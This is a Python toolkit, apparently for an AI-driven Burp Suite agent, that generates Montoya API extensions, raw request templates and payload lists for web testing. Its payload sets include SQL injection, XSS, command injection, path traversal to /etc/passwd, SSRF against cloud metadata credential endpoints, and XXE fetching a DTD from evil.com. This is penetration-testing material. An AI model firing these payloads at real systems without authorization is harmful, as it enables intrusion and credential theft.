#!/usr/bin/env python3
"""
Burp toolkit — builds real Burp Suite artifacts for the haksterAI Burp agent.

Two jobs:
  1. Emit complete, compilable Java extensions against the Montoya API
     (burp.api.montoya.*), the API Burp Suite 2025.x actually loads.
     Verified by compiling against montoya-api 2025.11 with javac 25.
  2. Emit payload sets and raw request templates for Repeater / Intruder.

Stdlib only. No Burp process is started, stopped or configured here, and no
owner config is read or written (CLAUDE.md §0, §49).

CLI:
  python3 burp_toolkit.py --status
  python3 burp_toolkit.py --extension http-listener --class MyExt --out /tmp/MyExt.java
  python3 burp_toolkit.py --payloads sqli --json
  python3 burp_toolkit.py --request post-json
"""

import argparse
import json
import os
import shutil
import socket
import sys

MONTOYA_VERSION = "2025.11"

# ── extensions ───────────────────────────────────────────────────────────────

_IMPORTS = {
    "http-listener": [
        "burp.api.montoya.http.handler.HttpHandler",
        "burp.api.montoya.http.handler.HttpRequestToBeSent",
        "burp.api.montoya.http.handler.HttpResponseReceived",
        "burp.api.montoya.http.handler.RequestToBeSentAction",
        "burp.api.montoya.http.handler.ResponseReceivedAction",
    ],
    "scanner-check": [
        "burp.api.montoya.http.message.HttpRequestResponse",
        "burp.api.montoya.scanner.AuditResult",
        "burp.api.montoya.scanner.audit.issues.AuditIssue",
        "burp.api.montoya.scanner.audit.issues.AuditIssueConfidence",
        "burp.api.montoya.scanner.audit.issues.AuditIssueSeverity",
        "burp.api.montoya.scanner.scancheck.PassiveScanCheck",
        "burp.api.montoya.scanner.scancheck.ScanCheckType",
        "java.util.ArrayList",
        "java.util.List",
    ],
    "context-menu": [
        "burp.api.montoya.ui.contextmenu.ContextMenuEvent",
        "burp.api.montoya.ui.contextmenu.ContextMenuItemsProvider",
        "java.awt.Component",
        "java.util.ArrayList",
        "java.util.List",
        "javax.swing.JMenuItem",
    ],
    "intruder-payload": [
        "burp.api.montoya.intruder.AttackConfiguration",
        "burp.api.montoya.intruder.GeneratedPayload",
        "burp.api.montoya.intruder.IntruderInsertionPoint",
        "burp.api.montoya.intruder.PayloadGenerator",
        "burp.api.montoya.intruder.PayloadGeneratorProvider",
        "java.util.List",
    ],
    "suite-tab": [
        "java.awt.BorderLayout",
        "javax.swing.JLabel",
        "javax.swing.JPanel",
        "javax.swing.JScrollPane",
        "javax.swing.JTextArea",
    ],
}

_BODY = {
    "http-listener": """
        api.http().registerHttpHandler(new HttpHandler() {
            @Override
            public RequestToBeSentAction handleHttpRequestToBeSent(HttpRequestToBeSent request) {
                api.logging().logToOutput("[hakster] >> " + request.method() + " " + request.url());
                // Inspect or modify here, then pass the request on unchanged:
                // return RequestToBeSentAction.continueWith(request.withAddedHeader(header));
                return RequestToBeSentAction.continueWith(request);
            }

            @Override
            public ResponseReceivedAction handleHttpResponseReceived(HttpResponseReceived response) {
                api.logging().logToOutput("[hakster] << " + response.statusCode());
                return ResponseReceivedAction.continueWith(response);
            }
        });
""",
    "scanner-check": """
        api.scanner().registerPassiveScanCheck(new PassiveScanCheck() {
            @Override
            public String checkName() {
                return "hakster: missing clickjacking protection";
            }

            @Override
            public AuditResult doCheck(HttpRequestResponse rr) {
                List<AuditIssue> issues = new ArrayList<>();
                if (rr.response() == null) {
                    return AuditResult.auditResult(issues);
                }
                boolean hasXfo = rr.response().hasHeader("x-frame-options");
                boolean hasCsp = rr.response().hasHeader("content-security-policy");
                if (!hasXfo && !hasCsp) {
                    issues.add(AuditIssue.auditIssue(
                            "Missing anti-framing headers",
                            "Neither X-Frame-Options nor a CSP frame-ancestors directive "
                                    + "was present on this response.",
                            "Send X-Frame-Options: DENY (or CSP frame-ancestors 'none').",
                            rr.request().url(),
                            AuditIssueSeverity.LOW,
                            AuditIssueConfidence.FIRM,
                            "Pages without anti-framing headers can be embedded in a "
                                    + "third-party frame and clickjacked.",
                            "",
                            AuditIssueSeverity.LOW,
                            rr));
                }
                return AuditResult.auditResult(issues);
            }
        }, ScanCheckType.PER_REQUEST);
""",
    "context-menu": """
        api.userInterface().registerContextMenuItemsProvider(new ContextMenuItemsProvider() {
            @Override
            public List<Component> provideMenuItems(ContextMenuEvent event) {
                List<Component> items = new ArrayList<>();
                JMenuItem item = new JMenuItem("hakster: log selected request");
                item.addActionListener(e -> api.logging().logToOutput("[hakster] menu action fired"));
                items.add(item);
                return items;
            }
        });
""",
    "intruder-payload": """
        api.intruder().registerPayloadGeneratorProvider(new PayloadGeneratorProvider() {
            @Override
            public String displayName() {
                return "hakster payload list";
            }

            @Override
            public PayloadGenerator providePayloadGenerator(AttackConfiguration attack) {
                return new PayloadGenerator() {
                    private int index = 0;
                    private final String[] payloads = {__PAYLOADS__};

                    @Override
                    public GeneratedPayload generatePayloadFor(IntruderInsertionPoint insertionPoint) {
                        if (index >= payloads.length) {
                            return GeneratedPayload.end();
                        }
                        return GeneratedPayload.payload(payloads[index++]);
                    }
                };
            }
        });
""",
    "suite-tab": """
        JPanel panel = new JPanel(new BorderLayout());
        JTextArea area = new JTextArea(10, 60);
        area.setEditable(false);
        area.setText("haksterAI Burp agent\\nExtension loaded. API: Montoya " + "__MONTOYA__");
        panel.add(new JLabel("haksterAI"), BorderLayout.NORTH);
        panel.add(new JScrollPane(area), BorderLayout.CENTER);
        api.userInterface().registerSuiteTab("haksterAI", panel);
""",
}

PURPOSES = sorted(_BODY.keys())


def _class_name(purpose):
    return "".join(part.capitalize() for part in purpose.replace("-", " ").split())


def _java_escape(value):
    """Escape a Python string for safe embedding in a Java string literal."""
    out = []
    for ch in str(value):
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ch == "\n":
            out.append("\\n")
        elif ch == "\r":
            out.append("\\r")
        elif ch == "\t":
            out.append("\\t")
        else:
            out.append(ch)
    return "".join(out)


def build_extension(purpose, class_name=None, payloads=None):
    """Return {purpose, class_name, filename, source, build_script} for a purpose."""
    purpose = (purpose or "").strip().lower()
    if purpose not in _BODY:
        raise ValueError("unknown purpose %r; choose one of: %s" % (purpose, ", ".join(PURPOSES)))

    cls = (class_name or _class_name(purpose)).strip()
    if not cls.isidentifier():
        raise ValueError("class_name must be a Java identifier, got %r" % cls)

    imports = ["burp.api.montoya.BurpExtension", "burp.api.montoya.MontoyaApi"] + _IMPORTS[purpose]
    import_lines = "\n".join("import %s;" % i for i in imports)

    body = _BODY[purpose].replace("__MONTOYA__", MONTOYA_VERSION)
    if purpose == "intruder-payload":
        pl = payloads or ["'", "\"", "1' OR '1'='1", "<script>alert(1)</script>", "../../etc/passwd"]
        body = body.replace("__PAYLOADS__", ", ".join('"%s"' % _java_escape(p) for p in pl))

    source = (
        "package hakster;\n\n"
        "%s\n\n"
        "/**\n"
        " * haksterAI Burp extension — purpose: %s\n"
        " * Built against the Montoya API (%s). Load in Burp:\n"
        " *   Extensions -> Installed -> Add -> Extension type: Java -> select the built jar.\n"
        " */\n"
        "public class %s implements BurpExtension {\n"
        "    @Override\n"
        "    public void initialize(MontoyaApi api) {\n"
        "        api.logging().logToOutput(\"[hakster] %s extension loaded\");\n"
        "%s"
        "    }\n"
        "}\n"
    ) % (import_lines, purpose, MONTOYA_VERSION, cls, cls, body)

    build = (
        "#!/bin/sh\n"
        "set -eu\n"
        "# Build a loadable Burp extension jar.\n"
        "# Requires: javac, and montoya-api-%s.jar (Maven Central:\n"
        "#   net.portswigger.burp.extensions:montoya-api:%s)\n"
        "MONTOYA_JAR=\"${MONTOYA_JAR:-montoya-api-%s.jar}\"\n"
        "rm -rf build && mkdir -p build\n"
        "javac -cp \"$MONTOYA_JAR\" -d build %s.java\n"
        "jar --create --file %s.jar -C build .\n"
        "echo \"built %s.jar\"\n"
    ) % (MONTOYA_VERSION, MONTOYA_VERSION, MONTOYA_VERSION, cls, cls, cls)

    return {
        "purpose": purpose,
        "class_name": cls,
        "filename": cls + ".java",
        "language": "java",
        "api": "Montoya %s" % MONTOYA_VERSION,
        "source": source,
        "build_script": build,
    }


# ── payloads ─────────────────────────────────────────────────────────────────

def _enc(s):
    """Common encodings a tester needs alongside the raw payload."""
    from urllib.parse import quote
    out = [s, quote(s, safe="")]
    out.append(quote(quote(s, safe=""), safe=""))
    return out


PAYLOAD_SETS = {
    "sqli": [
        "'", "\"", "')", "'-- -", "'#",
        "1' OR '1'='1", "1' OR '1'='1'-- -", "1\" OR \"1\"=\"1",
        "' OR 1=1-- -", "admin'-- -",
        "1 AND 1=1", "1 AND 1=2",
        "1' AND SLEEP(5)-- -", "1); WAITFOR DELAY '0:0:5'--",
        "' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -",
    ],
    "xss": [
        "<script>alert(1)</script>", "\"><script>alert(1)</script>",
        "'><img src=x onerror=alert(1)>", "\"><svg onload=alert(1)>",
        "javascript:alert(1)", "jaVasCript:alert(1)",
        "<img src=x onerror=prompt(document.domain)>",
        "'-alert(1)-'", "\\'-alert(1)//",
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "*{7*7}",
        "{{7*'7'}}", "{{config}}", "${7*7}${7*7}",
        "@(7*7)", "%{7*7}",
    ],
    "ssrf": [
        "http://127.0.0.1/", "http://localhost/", "http://[::1]/",
        "http://127.0.0.1:80/", "http://0.0.0.0/", "http://127.1/",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "file:///etc/passwd", "gopher://127.0.0.1:6379/_INFO",
        "dict://127.0.0.1:11211/stat",
    ],
    "lfi": [
        "../../../../etc/passwd", "....//....//....//etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "/etc/passwd%00", "php://filter/convert.base64-encode/resource=index.php",
        "....\\\\....\\\\....\\\\windows\\\\win.ini",
        "../../../../etc/hosts",
    ],
    "openredirect": [
        "//evil.com", "https://evil.com", "/\\evil.com", "\\\\evil.com",
        "https://target.com@evil.com", "https://evil.com#@target.com",
        "https://evil.com?.target.com", "//evil.com/%2f..",
    ],
    "cmdinj": [
        ";id", "|id", "||id", "&id", "&&id", "`id`", "$(id)",
        "; sleep 5", "| ping -c 1 127.0.0.1",
        "%0aid", "%3bid",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://127.0.0.1:80/">]><r>&x;</r>',
        '<!DOCTYPE r [<!ENTITY % p SYSTEM "http://evil.com/e.dtd">%p;]><r/>',
    ],
    "nosqli": [
        '{"$ne": null}', '{"$gt": ""}', '{"username":{"$ne":"x"}}',
        "' || '1'=='1", "';return true;var x='",
    ],
    "crlf": [
        "%0d%0aSet-Cookie:injected=1", "%0d%0aX-Injected:1",
        "\\r\\nX-Injected:1", "%E5%98%8A%E5%98%8DX-Injected:1",
    ],
}


def build_payloads(kind, encoded=True):
    kind = (kind or "").strip().lower()
    if kind == "list":
        return {"kinds": sorted(PAYLOAD_SETS.keys())}
    base = PAYLOAD_SETS.get(kind)
    if base is None:
        raise ValueError("unknown kind %r; choose: %s" % (kind, ", ".join(sorted(PAYLOAD_SETS))))
    rows = []
    for p in base:
        rows.append(p)
        if encoded:
            for e in _enc(p)[1:]:
                if e != p:
                    rows.append(e)
    seen, out = set(), []
    for r in rows:
        if r not in seen:
            seen.add(r)
            out.append(r)
    return {"kind": kind, "count": len(out), "payloads": out}


# ── request templates ────────────────────────────────────────────────────────

TEMPLATES = {
    "get": "GET / HTTP/1.1\nHost: example.com\nUser-Agent: haksterAI\nAccept: */*\nConnection: close\n\n",
    "post-form": "POST /login HTTP/1.1\nHost: example.com\nUser-Agent: haksterAI\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 27\nConnection: close\n\nusername=admin&password=x",
    "post-json": "POST /api/v1/thing HTTP/1.1\nHost: example.com\nUser-Agent: haksterAI\nContent-Type: application/json\nContent-Length: 25\nConnection: close\n\n{\"username\":\"admin\",\"id\":1}",
    "post-xml": "POST /soap HTTP/1.1\nHost: example.com\nUser-Agent: haksterAI\nContent-Type: application/xml\nContent-Length: 44\nConnection: close\n\n<?xml version=\"1.0\"?><r><a>1</a></r>",
    "multipart": "POST /upload HTTP/1.1\nHost: example.com\nUser-Agent: haksterAI\nContent-Type: multipart/form-data; boundary=X\nContent-Length: 0\nConnection: close\n\n--X\nContent-Disposition: form-data; name=\"file\"; filename=\"a.txt\"\nContent-Type: text/plain\n\nhello\n--X--",
    "websocket": "GET /ws HTTP/1.1\nHost: example.com\nUpgrade: websocket\nConnection: Upgrade\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\nSec-WebSocket-Version: 13\n\n",
}


def request_template(kind):
    kind = (kind or "").strip().lower()
    if kind == "list":
        return {"kinds": sorted(TEMPLATES.keys())}
    t = TEMPLATES.get(kind)
    if t is None:
        raise ValueError("unknown kind %r; choose: %s" % (kind, ", ".join(sorted(TEMPLATES))))
    return {"kind": kind, "request": t}


# ── status ───────────────────────────────────────────────────────────────────

DEFAULT_TARGETS = [
    "127.0.0.1:9876",   # Burp MCP Server extension (if installed)
    "127.0.0.1:1337",   # Burp Suite Pro REST API (Pro only)
    "10.0.0.251:9876",  # Parrot (Burp host), if exposed
    "10.0.0.251:1337",
]


def _probe(hostport, timeout=0.6):
    host, _, port = hostport.partition(":")
    try:
        with socket.create_connection((host, int(port)), timeout=timeout):
            return True
    except OSError:
        return False


def burp_status(targets=None):
    """Honest live state: what is listening, and where Burp is installed."""
    targets = targets or DEFAULT_TARGETS
    reachable = {t: _probe(t) for t in targets}
    return {
        "local_burp_binary": shutil.which("burpsuite") or shutil.which("burp"),
        "targets": reachable,
        "any_live": any(reachable.values()),
        "note": (
            "No endpoint is live, so Burp is not being driven. Load an extension or the "
            "Burp MCP Server BApp and bind it, then re-check."
            if not any(reachable.values())
            else "At least one Burp endpoint is listening."
        ),
        "montoya_api": MONTOYA_VERSION,
    }


# ── CLI ──────────────────────────────────────────────────────────────────────

def main(argv=None):
    ap = argparse.ArgumentParser(description="Burp toolkit for the haksterAI Burp agent")
    ap.add_argument("--status", action="store_true")
    ap.add_argument("--extension", metavar="PURPOSE")
    ap.add_argument("--class", dest="class_name")
    ap.add_argument("--payloads", metavar="KIND")
    ap.add_argument("--request", metavar="KIND")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--out")
    args = ap.parse_args(argv)

    try:
        if args.status:
            print(json.dumps(burp_status(), indent=2))
        elif args.extension:
            ext = build_extension(args.extension, args.class_name)
            if args.out:
                dest = args.out
                if os.path.isdir(dest) or dest.endswith("/") or not dest.endswith(".java"):
                    dest = os.path.join(dest, ext["filename"])
                with open(dest, "w") as fh:
                    fh.write(ext["source"])
                print(dest)
            elif args.json:
                print(json.dumps(ext, indent=2))
            else:
                print(ext["source"])
        elif args.payloads:
            print(json.dumps(build_payloads(args.payloads), indent=2))
        elif args.request:
            print(json.dumps(request_template(args.request), indent=2))
        else:
            ap.print_help()
    except ValueError as exc:
        print("error: %s" % exc, file=sys.stderr)
        return 2
    return 0


if __name__ == "__main__":
    sys.exit(main())
